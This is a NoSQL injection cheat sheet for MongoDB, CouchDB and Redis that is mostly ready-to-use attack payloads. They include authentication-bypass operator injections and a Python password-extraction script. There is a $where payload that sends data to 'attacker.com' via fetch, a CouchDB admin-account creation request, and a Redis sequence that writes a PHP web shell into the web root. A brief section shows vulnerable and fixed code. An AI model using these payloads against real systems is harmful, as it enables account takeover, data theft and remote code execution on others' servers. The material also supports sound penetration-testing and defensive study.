# NoSQL Injection

## Overview

NoSQL injection targets NoSQL databases (MongoDB, CouchDB, Redis, etc.) by manipulating queries through unsanitized user input. Unlike SQL injection, NoSQL injection exploits query operators, JSON structures, and JavaScript execution rather than SQL syntax.

## MongoDB Injection

### Authentication Bypass

```json
// Original query:
// db.users.find({username: INPUT, password: INPUT})

// Using $ne (not equal) operator
{"username": "admin", "password": {"$ne": ""}}
{"username": "admin", "password": {"$ne": "invalid"}}

// Using $gt (greater than)
{"username": "admin", "password": {"$gt": ""}}

// Using $exists
{"username": "admin", "password": {"$exists": true}}

// Using $regex
{"username": "admin", "password": {"$regex": ".*"}}

// Both fields with operators (bypass without knowing username)
{"username": {"$ne": ""}, "password": {"$ne": ""}}
{"username": {"$gt": ""}, "password": {"$gt": ""}}
```

### URL Parameter Injection

```
# PHP/Express apps often parse array notation into objects
username=admin&password[$ne]=invalid
username=admin&password[$gt]=
username[$ne]=invalid&password[$ne]=invalid
username[$gt]=&password[$gt]=
username[$regex]=admin&password[$ne]=invalid
username=admin&password[$regex]=.*
```

### Operator Injection

```json
// $in - match any value in array
{"username": {"$in": ["admin", "root", "administrator"]}}

// $nin - not in array
{"username": {"$nin": []}, "password": {"$ne": ""}}

// $or - logical OR
{"$or": [{"username": "admin"}, {"username": "root"}], "password": {"$ne": ""}}

// $and
{"$and": [{"username": "admin"}, {"password": {"$ne": ""}}]}

// $where - server-side JavaScript execution
{"$where": "this.username == 'admin' && this.password != ''"}
{"$where": "return true"}
{"$where": "1==1"}
```

### Data Extraction with $regex

Extract data character by character:

```json
// Test if password starts with 'a'
{"username": "admin", "password": {"$regex": "^a"}}
// Test if password starts with 'ab'
{"username": "admin", "password": {"$regex": "^ab"}}
// Continue until full password is extracted

// Case-insensitive
{"username": "admin", "password": {"$regex": "^a", "$options": "i"}}
```

```python
# Automated extraction script
import requests
import string

password = ""
charset = string.ascii_letters + string.digits + string.punctuation

while True:
    found = False
    for c in charset:
        payload = {
            "username": "admin",
            "password": {"$regex": f"^{re.escape(password + c)}"}
        }
        r = requests.post(url, json=payload)
        if "success" in r.text:
            password += c
            found = True
            break
    if not found:
        break
print(f"Password: {password}")
```

### $where JavaScript Injection

```json
// Time-based detection
{"$where": "sleep(5000)"}
{"$where": "this.a > sleep(5000)"}

// Data exfiltration via timing
{"$where": "if(this.password.charAt(0)=='a'){sleep(5000)}"}

// DNS exfiltration (if DNS resolution available)
{"$where": "this.password.match(/^a/) ? fetch('http://attacker.com/a') : 1"}
```

### MongoDB Aggregation Pipeline Injection

```json
// If user input is inserted into an aggregation pipeline
[{"$match": {"username": "admin"}}, {"$lookup": {"from": "users", "localField": "x", "foreignField": "y", "as": "leaked"}}]
```

## Blind NoSQL Injection

### Boolean-Based

```
# True condition (normal response)
username=admin&password[$regex]=^.{0,100}$

# False condition (error/different response)
username=admin&password[$regex]=^ZZZZZ

# Extract data by comparing responses
username=admin&password[$regex]=^a    -> different response = starts with 'a'
username=admin&password[$regex]=^b    -> normal response = does not start with 'b'
```

### Time-Based

```json
// Using $where with sleep
{"username": "admin", "$where": "if(this.password.match(/^a/)){sleep(5000);return true;}return false;"}

// Shorter syntax
{"$where": "this.password[0]=='a' && sleep(5000)"}
```

### Error-Based

```json
// Trigger different error conditions based on data
{"username": "admin", "password": {"$regex": "^a("}}
// Invalid regex = error if the regex engine processes it
// vs
{"username": "admin", "password": {"$regex": "^a"}}
// Valid regex = no error
```

## CouchDB Injection

### API-Based Attacks

```bash
# CouchDB uses HTTP API
# List all databases
GET /_all_dbs

# Get all documents
GET /database/_all_docs
GET /database/_all_docs?include_docs=true

# View injection
GET /database/_design/app/_view/by_name?key="admin"

# Create admin user (if admin party mode)
PUT /_users/org.couchdb.user:attacker
{"name":"attacker","password":"password","roles":["_admin"],"type":"user"}
```

### CouchDB Mango Query Injection

```json
// Mango queries use similar operators to MongoDB
{"selector": {"username": "admin", "password": {"$gt": ""}}}
{"selector": {"$or": [{"username": "admin"}, {"username": "root"}]}}
```

## Redis Injection

```
# If user input is inserted into Redis commands
# Command injection via CRLF
input\r\nSET evil "payload"\r\n

# Common exploitation
SET key value
CONFIG SET dir /var/www/html
CONFIG SET dbfilename shell.php
SET payload "<?php system($_GET['cmd']); ?>"
SAVE

# Via SSRF + gopher protocol
gopher://127.0.0.1:6379/_CONFIG%20SET%20dir%20/var/www/html%0d%0a...
```

## Common Vulnerable Code Patterns

### Node.js / Express

```javascript
// VULNERABLE - directly using req.body in query
app.post('/login', (req, res) => {
    db.collection('users').findOne({
        username: req.body.username,
        password: req.body.password   // Can be an object like {$ne: ""}
    });
});

// SAFE - explicitly converting to string
app.post('/login', (req, res) => {
    db.collection('users').findOne({
        username: String(req.body.username),
        password: String(req.body.password)
    });
});
```

### PHP

```php
// VULNERABLE - using $_GET directly
$query = array("username" => $_GET['username'], "password" => $_GET['password']);
$cursor = $collection->find($query);

// Input: username=admin&password[$ne]=
// Results in: {"username": "admin", "password": {"$ne": ""}}
```

### Python (PyMongo)

```python
# VULNERABLE
query = {"username": request.form["username"], "password": request.form["password"]}
user = db.users.find_one(query)

# If the framework parses JSON body, operator injection is possible
```

## Content-Type Manipulation

```http
# If the app accepts form data, try sending JSON instead
POST /login HTTP/1.1
Content-Type: application/json

{"username": "admin", "password": {"$ne": ""}}

# Or URL-encoded array syntax
POST /login HTTP/1.1
Content-Type: application/x-www-form-urlencoded

username=admin&password[$ne]=
```

## Detection Methodology

1. Identify NoSQL database in use (error messages, headers, technology stack)
2. Test for operator injection via URL parameters (`param[$ne]=value`)
3. Switch Content-Type to `application/json` and inject operators
4. Test authentication bypass with `$ne`, `$gt`, `$regex`
5. Attempt boolean-based data extraction with `$regex`
6. Test `$where` injection for JavaScript execution
7. Try time-based payloads with `sleep()` in `$where`

## Quick Reference: MongoDB Operators

| Operator | Description | Example |
|----------|-------------|---------|
| `$eq` | Equal | `{"field": {"$eq": "value"}}` |
| `$ne` | Not equal | `{"field": {"$ne": ""}}` |
| `$gt` | Greater than | `{"field": {"$gt": ""}}` |
| `$gte` | Greater or equal | `{"field": {"$gte": ""}}` |
| `$lt` | Less than | `{"field": {"$lt": "~"}}` |
| `$in` | In array | `{"field": {"$in": ["a","b"]}}` |
| `$nin` | Not in array | `{"field": {"$nin": []}}` |
| `$regex` | Regex match | `{"field": {"$regex": "^admin"}}` |
| `$exists` | Field exists | `{"field": {"$exists": true}}` |
| `$where` | JS expression | `{"$where": "return true"}` |
| `$or` | Logical OR | `{"$or": [{...}, {...}]}` |

## Tools

- **NoSQLMap**: Automated NoSQL injection scanner
- **nosqli**: Fast NoSQL injection CLI tool
- **Burp Suite**: Manual testing with Repeater, Intruder for regex extraction
- **mongosh**: MongoDB shell for testing queries locally
